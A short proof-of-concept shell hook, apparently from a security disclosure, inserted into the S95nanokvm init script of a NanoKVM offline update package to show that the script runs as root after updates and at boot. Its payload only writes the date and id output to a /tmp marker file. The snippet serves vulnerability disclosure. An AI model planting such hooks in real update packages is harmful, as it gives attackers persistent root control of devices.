# --- B12-24 PoC hook: attacker-added lines inserted after the shebang of the update package's
# S95nanokvm (the only modification compared with the vendor /kvmapp tree) ---
# Executed as root: NanoKVM-Server (uid 0) runs "/kvmapp/system/init.d/S95nanokvm restart" after an
# offline update; init (rcS) runs the same script at every boot.
( echo "PoC hook executed: $(date -u +%FT%TZ)"; id; echo "marker written by uid $(id -u) from $0" ) > /tmp/poc-update-hook.txt 2>&1
# --- end PoC hook ---
